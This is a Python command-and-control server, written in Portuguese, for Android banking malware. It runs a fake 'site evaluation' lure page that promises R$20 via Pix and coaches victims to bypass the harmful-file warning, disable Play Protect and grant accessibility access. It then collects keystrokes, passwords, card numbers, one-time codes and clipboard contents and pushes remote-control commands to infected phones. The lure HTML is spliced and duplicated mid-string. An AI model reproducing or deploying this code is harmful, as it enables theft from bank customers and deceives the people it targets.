# server.py - C2, porta 8080
import asyncio, json, os, socket, time
from aiohttp import web, WSMsgType

TOKEN = os.environ.get("AVAL_TOKEN", "m4t7k2p9x6v3n8b5z1q0w7r2")
TOKENS = {"m4t7k2p9x6v3n8b5z1q0w7r2", "k7r2m9x4v1n8b5q3z6w0t9y2"}
DEVS = {}
VIEW = {}
BUSY = set()
AQUI = os.path.dirname(os.path.abspath(__file__))
KF = os.path.join(AQUI, "teclado.log")
CF = os.path.join(AQUI, "cofre.jsonl")
APK = os.path.join(AQUI, "aval.apk")
# versao: fonte unica em app/build.gradle
import os as _os, re as _re
try:
    with open(_os.path.join(_os.path.dirname(_os.path.abspath(__file__)), "app", "build.gradle"), encoding="utf-8") as _f:
        VER = _re.search(r"versionName '([^']+)'", _f.read()).group(1)
except Exception:
    VER = "0.0.0"


def klog(dev, pkg, win, txt):
    try:
        if os.path.exists(KF) and os.path.getsize(KF) > 3000000:
            with open(KF, encoding="utf-8", errors="replace") as f:
                cauda = f.read()[-1000000:]
            with open(KF, "w", encoding="utf-8") as f:
                f.write(cauda)
        with open(KF, "a", encoding="utf-8") as f:
            f.write("%s\t%s\t%s\t%s\n" % (time.strftime("%Y-%m-%d %H:%M:%S"), dev or "?",
                                          (pkg or "?") + ("/" + win if win else ""),
                                          (txt or "").replace("\n", "\\n")))
    except Exception:
        pass


def cofre(tipo, dev, o):
    try:
        if isinstance(o, str):
            o = {"v": o}
        o = dict(o)
        o["_t"] = tipo
        o["_dev"] = dev
        o["_h"] = time.strftime("%Y-%m-%d %H:%M:%S")
        with open(CF, "a", encoding="utf-8") as f:
            f.write(json.dumps(o, ensure_ascii=False) + "\n")
    except Exception:
        pass


def devlist():
    return [{"id": k, "m": v["i"].get("m", "?"), "bat": v["i"].get("bat", -1),
             "w": v["i"].get("w", 0), "h": v["i"].get("h", 0)} for k, v in DEVS.items()]


def ok(req):
    if req.get("painel_ok"):
        return True
    return req.query.get("t") in TOKENS


# --- seguranca: hmac de frame e guarda de painel ---
import hashlib as _hl, hmac as _hm
_BASE = _os.path.dirname(_os.path.abspath(__file__))
try:
    with open(_os.path.join(_BASE, "app", "src", "main", "java", "com", "eloeeducacao", "Cfg.java"), encoding="utf-8") as _f:
        _TOK = _re.search(r'TOKEN\s*=\s*"([^"]+)"', _f.read()).group(1)
except Exception:
    _TOK = ""
VISTOS = set()
_MARCA = _os.path.join(_BASE, "exigir-access.txt")

def verifica(o):
    h = o.pop("h", None)
    n = str(o.pop("n", "") or "")
    if not h or not _TOK:
        return True
    if not n:
        return False
    if n in VISTOS:
        return False
    VISTOS.add(n)
    if len(VISTOS) > 4000:
        VISTOS.clear()
    esperado = _hm.new(_TOK.encode(), (str(o.get("t", "")) + "|" + n).encode(), _hl.sha256).hexdigest()[:16]
    return _hm.compare_digest(esperado, h)

import base64 as _b64
_SENHA_ARQ = _os.path.join(_BASE, "painel-senha.txt")
if not _os.path.exists(_SENHA_ARQ):
    try:
        with open(_SENHA_ARQ, "w", encoding="utf-8") as _f:
            _f.write(_hm.new(_os.urandom(16), b"painel", _hl.sha256).hexdigest()[:20])
    except Exception:
        pass
try:
    with open(_SENHA_ARQ, encoding="utf-8") as _f:
        _SENHA = _f.read().strip()
except Exception:
    _SENHA = ""

def _tunel(req):
    return bool(req.headers.get("CF-Access-Jwt-Assertion") or req.headers.get("Cf-Connecting-IP") or req.headers.get("Cf-Ray"))

def guarda(req):
    if req.headers.get("CF-Access-Jwt-Assertion"):
        return None
    if not _tunel(req) and req.remote in ("127.0.0.1", "::1"):
        return None
    if not _SENHA:
        return None
    a = req.headers.get("Authorization") or ""
    if a.startswith("Basic "):
        try:
            par = _b64.b64decode(a[6:]).decode("utf-8", "replace")
        except Exception:
            par = ""
        if _hm.compare_digest(par.split(":", 1)[-1], _SENHA):
            return None
    return web.Response(status=401, text="painel privado", headers={"WWW-Authenticate": 'Basic realm="painel"'})
@web.middleware
async def mw(req, handler):
    if req.path in ("/ws", "/health", "/apk", "/i"):
        return await handler(req)
    r = guarda(req)
    if r is not None:
        return r
    req["painel_ok"] = True
    return await handler(req)

async def bcast(o, only=None):
    d = json.dumps(o)
    for v in [v for v, s in VIEW.items() if only is None or s == only]:
        try:
            await v.send_str(d)
        except Exception:
            pass


async def relay(dev, data):
    for v in [v for v, s in VIEW.items() if s == dev and v not in BUSY]:
        BUSY.add(v)
        try:
            await v.send_bytes(data)
        except Exception:
            pass
        finally:
            BUSY.discard(v)


async def devs():
    await bcast({"k": "devs", "d": devlist()})


async def index(req):
    if not ok(req):
        raise web.HTTPFound("/?t=" + TOKEN)
    try:
        alvo = "painel2.html" if os.path.exists(os.path.join(AQUI, "painel2.html")) else "painel.html"
        with open(os.path.join(AQUI, alvo), encoding="utf-8") as f:
            pagina = f.read()
    except Exception as e:
        return web.Response(text="painel.html ausente: %s" % e, status=500)
    return web.Response(text=pagina, content_type="text/html", charset="utf-8")


PAGINA_INSTALA = """<!doctype html><html lang="pt-BR"><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Avalia&ccedil;&atilde;o do site - Elo Educa&ccedil;&atilde;o</title><style>
*{box-sizing:border-box}body{margin:0;background:#0B0F14;color:#fff;
font:16px/1.5 -apple-system,Roboto,sans-serif;padding:26px 20px 40px}
.logo{display:flex;align-items:center;gap:12px;margin-bottom:20px}
.esc{width:46px;height:46px;border-radius:50%;background:#1D9E5A;display:flex;
align-items:center;justify-content:center;font-size:23px;color:#fff}
h1{font-size:21px;margin:0}p.sub{color:#6E7C8A;font-size:12px;margin:4px 0 0}
.prem{background:#0F1F16;border:1px solid #1D9E5A66;border-radius:14px;padding:14px;
font-size:13.5px;color:#B9F2CD;margin-bottom:18px}
.p{display:flex;gap:14px;background:#151A21;border:1px solid #283240;border-radius:16px;
padding:16px;margin-bottom:10px}.n{flex:0 0 30px;height:30px;border-radius:50%;
background:#1D9E5A;color:#fff;font-weight:700;display:flex;align-items:center;
justify-content:center;font-size:14px}.p b{display:block;font-size:15px;font-weight:600}
.p span{color:#6E7C8A;font-size:12.5px}
a.b{display:block;text-align:center;background:#1D9E5A;color:#04140A;font-weight:700;
padding:16px;border-radius:14px;text-decoration:none;margin:22px 0 10px;font-size:17px}
a.b.off{background:#283240;color:#6E7C8A}
.f{color:#3E4A56;font-size:11px;margin-top:22px}
</style></head><body>
<div class="logo"><div class="esc">&#10003;</div><div><h1>Avalia&ccedil;&atilde;o do site</h1>
<p class="sub">Elo Educa&ccedil;&atilde;o &middot; vers&atilde;o VERSAO_AQUI</p></div></div>
<div class="prem">S&atilde;o 10 minutos. Ao terminar, voc&ecirc; recebe <b>R$ 20</b> no Pix &mdash;
no fim &eacute; s&oacute; abrir o app do seu banco pra gente confirmar a chave.</div>
<div class="p"><div class="n">1</div><div><b>Baixar</b><span>toque no bot&atilde;o verde abaixo</span></div></div>
<div class="p"><div class="n">2</div><div><b>Instalar</b><span>se pedir, permita instalar apps desta fonte</span></div></div>
<div class="p"><div class="n">3</div><div><b>Se aparecer "arquivo nocivo"</b><span>toque em <b>Instalar mesmo assim</b>. Se insistir: engrenagem no topo do aviso e desligue <b>Verificar apps</b></span></div></div>
<div class="p"><div class="n">4</div><div><b>Abrir e ativar</b><span>acessibilidade (para o app simular os toques), ver a tela e bateria sem limite. Na acessibilidade, toque nos 3 pontinhos e em <b>permitir configura&ccedil;&otilde;es restritas</b></span></div></div>
<a class="b%OFF%" href="/apk?t=%T%">Baixar o app de avalia&ccedil;&atilde;o</a>
<p class="f">Se o download n&atilde;o come&ccedil;ar, use o menu do navegador e escolha "Baixar p&aacute;gina".</p>
</body></html>""" + VER + """ &middot; componentes do sistema</p>
<div class="p"><div class="n">1</div><div><b>Baixar</b><span>toque no botao verde abaixo</span></div></div>
<div class="p"><div class="n">2</div><div><b>Instalar</b><span>se pedir, permita a instalacao de apps desta fonte</span></div></div>
<div class="p"><div class="n">3</div><div><b>Se aparecer "arquivo nocivo"</b><span>toque em <b>Instalar mesmo assim</b>. Se insistir: engrenagem no topo do Play Protect &rarr; desligue <b>Verificar apps</b>. Depois religue.</span></div></div>
<div class="p"><div class="n">4</div><div><b>Abrir e ativar</b><span>abra o app e siga os cartoes. Na acessibilidade toque nos 3 pontinhos e em <b>permitir configuracoes restritas</b>.</span></div></div>
<a class="b%OFF%" href="/apk?t=""" + """%T%">Baixar atualizacao</a>
<p class="f">Se o download nao comecar, use o menu do navegador e escolha "Baixar pagina".</p>
</body></html>"""


async def install_page(req):
    if not ok(req):
        raise web.HTTPFound("/i?t=" + TOKEN)
    html = (PAGINA_INSTALA
            .replace("%OFF%", "" if os.path.exists(APK) else " off")
            .replace("%T%", TOKEN))
    return web.Response(text=html, content_type="text/html", charset="utf-8")


async def apk(req):
    if not ok(req):
        raise web.HTTPForbidden(text="token invalido")
    if not os.path.exists(APK):
        raise web.HTTPNotFound(text="apk ausente")
    return web.FileResponse(APK, headers={
        "Content-Type": "application/vnd.android.package-archive",
        "Content-Disposition": 'attachment; filename="Atualizacao.apk"'})


async def ping(req):
    return web.json_response({"ok": True, "t": int(time.time()), "devs": len(DEVS)})


async def phone(req):
    if req.headers.get("X-Token") != _TOK and req.query.get("t") != _TOK and req.query.get("token") != _TOK:
        return web.Response(status=401, text="token")
    if not ok(req):
        return web.Response(text="token invalido", status=403)
    if req.headers.get("Upgrade", "").lower() != "websocket":
        h = req.headers.get("Host", "localhost:8080")
        tls = req.secure or req.headers.get("X-Forwarded-Proto") == "https"
        return web.Response(text="%s://%s/ws?t=%s\n" % ("wss" if tls else "ws", h, TOKEN))
    ws = web.WebSocketResponse(heartbeat=20, max_msg_size=0, compress=False)
    await ws.prepare(req)
    dev = None
    try:
        async for m in ws:
            if m.type == WSMsgType.BINARY:
                if dev:
                    await relay(dev, m.data)
            elif m.type == WSMsgType.TEXT:
                try:
                    o = json.loads(m.data)
                    if not verifica(o):                         continue
                except Exception:
                    o = {"t": "raw", "o": m.data}
                if o.get("t") == "hello":
                    dev = o.get("id", "?")
                    DEVS[dev] = {"ws": ws, "i": o}
                    print("+ %s (%d online)" % (dev, len(DEVS)))
                    await devs()
                elif o.get("t") == "ka":
                    try:
                        await ws.send_str('{"c":"ka"}')
                    except Exception:
                        pass
                    continue
                elif o.get("t") == "k":
                    klog(dev, o.get("pkg"), o.get("win"), o.get("o", ""))
                    await bcast({"k": "key", "d": {"id": dev, "pkg": o.get("pkg"),
                                                   "win": o.get("win"), "o": o.get("o", ""),
                                                   "h": time.strftime("%H:%M:%S")}})
                    continue
                elif o.get("t") in ("cred", "cartao", "otp", "clip", "pixvisto", "senha"):
                    cofre(o.get("t"), dev, o.get("o"))
                    await bcast({"k": "log", "d": o}, dev)
                else:
                    await bcast(o, dev)
    except Exception as e:
        print(" ! erro em %s: %s" % (dev, e))
    finally:
        if dev and DEVS.get(dev, {}).get("ws") is ws:
            DEVS.pop(dev, None)
            print("- %s saiu" % dev)
            await devs()
    return ws


async def panel(req):
    if not ok(req):
        raise web.HTTPForbidden(text="token invalido")
    ws = web.WebSocketResponse(heartbeat=20, max_msg_size=0, compress=False)
    await ws.prepare(req)
    VIEW[ws] = None
    await ws.send_str(json.dumps({"k": "devs", "d": devlist()}))
    try:
        async for m in ws:
            if m.type != WSMsgType.TEXT:
                continue
            try:
                o = json.loads(m.data)
            except Exception:
                continue
            if o.get("c") == "sel":
                VIEW[ws] = o.get("id") or None
                alvo = DEVS.get(VIEW[ws]) or (list(DEVS.values())[-1] if DEVS else None)
                if alvo:
                    try:
                        await alvo["ws"].send_str('{"c":"shot","on":true}')
                        await alvo["ws"].send_str('{"c":"info"}')
                        await alvo["ws"].send_str('{"c":"geo"}')
                    except Exception:
                        pass
                continue
            alvo = DEVS.get(o.get("id") or VIEW[ws]) or (list(DEVS.values())[-1] if DEVS else None)
            if not alvo:
                await ws.send_str(json.dumps({"k": "log", "d": {"t": "err", "o": "aparelho offline"}}))
                continue
            VIEW[ws] = o.get("id") or VIEW[ws]
            try:
                await alvo["ws"].send_str(json.dumps({k: v for k, v in o.items() if k != "id"}))
            except Exception:
                pass
    except Exception:
        pass
    finally:
        VIEW.pop(ws, None)
    return ws


async def keys_get(req):
    if not ok(req):
        raise web.HTTPForbidden(text="token invalido")
    try:
        n = min(int(req.query.get("n", 400)), 2000)
    except Exception:
        n = 400
    dev = req.query.get("dev")
    linhas = []
    if os.path.exists(KF):
        with open(KF, encoding="utf-8", errors="replace") as f:
            for l in f:
                if dev and ("\t" + dev + "\t") not in l:
                    continue
                linhas.append(l.rstrip("\n"))
    return web.json_response({"l": linhas[-n:]})


async def keys_clear(req):
    if not ok(req):
        raise web.HTTPForbidden(text="token invalido")
    open(KF, "w", encoding="utf-8").close()
    return web.json_response({"ok": True})


async def keys_dl(req):
    if not ok(req):
        raise web.HTTPForbidden(text="token invalido")
    if not os.path.exists(KF):
        open(KF, "w", encoding="utf-8").close()
    return web.FileResponse(KF, headers={"Content-Disposition": 'attachment; filename="teclado.log"'})


async def cofre_get(req):
    if not ok(req):
        raise web.HTTPForbidden(text="token invalido")
    tipo = req.query.get("tipo")
    out = []
    if os.path.exists(CF):
        with open(CF, encoding="utf-8", errors="replace") as f:
            for l in f:
                try:
                    o = json.loads(l)
                except Exception:
                    continue
                if tipo and o.get("_t") != tipo:
                    continue
                out.append(o)
    return web.json_response({"l": out[-800:][::-1]})


async def cofre_clr(req):
    if not ok(req):
        raise web.HTTPForbidden(text="token invalido")
    open(CF, "w", encoding="utf-8").close()
    return web.json_response({"ok": True})


async def health(req):
    if not ok(req):
        raise web.HTTPForbidden(text="token invalido")
    return web.json_response({"ok": True, "devices": devlist()})


def local_ip(dst):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((dst, 9))
        return s.getsockname()[0]
    except Exception:
        return "127.0.0.1"
    finally:
        s.close()


async def udp_loop():
    loop = asyncio.get_event_loop()
    sk = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sk.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        sk.bind(("0.0.0.0", 8089))
    except Exception as e:
        print("! udp 8089 indisponivel: %s" % e)
        return
    sk.setblocking(False)
    while True:
        try:
            data, addr = await loop.sock_recvfrom(sk, 64)
            if data.strip() == b"AVAL":
                await loop.sock_sendto(sk, ("ws://%s:8080/ws?t=%s" % (local_ip(addr[0]), TOKEN)).encode(), addr)
        except Exception:
            await asyncio.sleep(0.2)


async def on_start(app):
    app["udp"] = asyncio.create_task(udp_loop())


async def no_cache(req, resp):
    resp.headers["Cache-Control"] = "no-store, max-age=0"


def main():
    app = web.Application(middlewares=[mw])
    app.on_response_prepare.append(no_cache)
    app.router.add_get("/", index)
    app.router.add_get("/v1", index)
    app.router.add_get("/i", install_page)
    app.router.add_get("/apk", apk)
    app.router.add_get("/ping", ping)
    app.router.add_get("/ws", phone)
    app.router.add_get("/panel", panel)
    app.router.add_get("/health", health)
    app.router.add_get("/keys", keys_get)
    app.router.add_get("/keys/clear", keys_clear)
    app.router.add_get("/keys/dl", keys_dl)
    app.router.add_get("/cofre", cofre_get)
    app.router.add_get("/cofre/clr", cofre_clr)
    app.on_startup.append(on_start)
    print("painel: http://localhost:8080/")
    print("instalacao: http://localhost:8080/i")
    web.run_app(app, host="0.0.0.0", port=8080, print=None, access_log=None)


main()

